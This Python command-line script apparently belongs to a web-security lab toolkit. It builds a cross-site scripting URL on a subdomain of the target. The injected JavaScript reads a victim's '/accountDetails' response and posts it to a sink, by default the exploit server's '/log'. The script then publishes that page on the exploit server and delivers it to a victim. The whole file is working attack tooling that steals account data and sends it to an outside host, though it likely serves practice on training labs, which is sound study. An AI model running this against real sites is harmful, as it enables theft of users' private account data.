#!/usr/bin/env python3
import argparse

from .. import exploit_server
from ..client import base_parser, host, origin
from . import vectors


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("exploit", help="exploit server URL")
    ap.add_argument("--path", default="/accountDetails")
    ap.add_argument("--sink", help="where the response is posted (default: exploit server /log)")
    ap.add_argument("--no-deliver", action="store_true")
    ap.add_argument("--template", default=vectors.STOCK, help="subdomain XSS URL template with {host} and {js} holes")
    args = ap.parse_args()
    exploit = origin(args.exploit)
    target = origin(args.url) + args.path
    sink = args.sink if args.sink is not None else exploit.rstrip("/") + "/log"
    js = vectors.exfil(target, sink).replace("+", "%2b")
    xss = args.template.format(host=host(args.url), js=js)
    body = vectors.RACE.format(xss=xss)
    url = exploit_server.publish(exploit, body, deliver=not args.no_deliver)
    print(url)
    print(body)


if __name__ == "__main__":
    main()
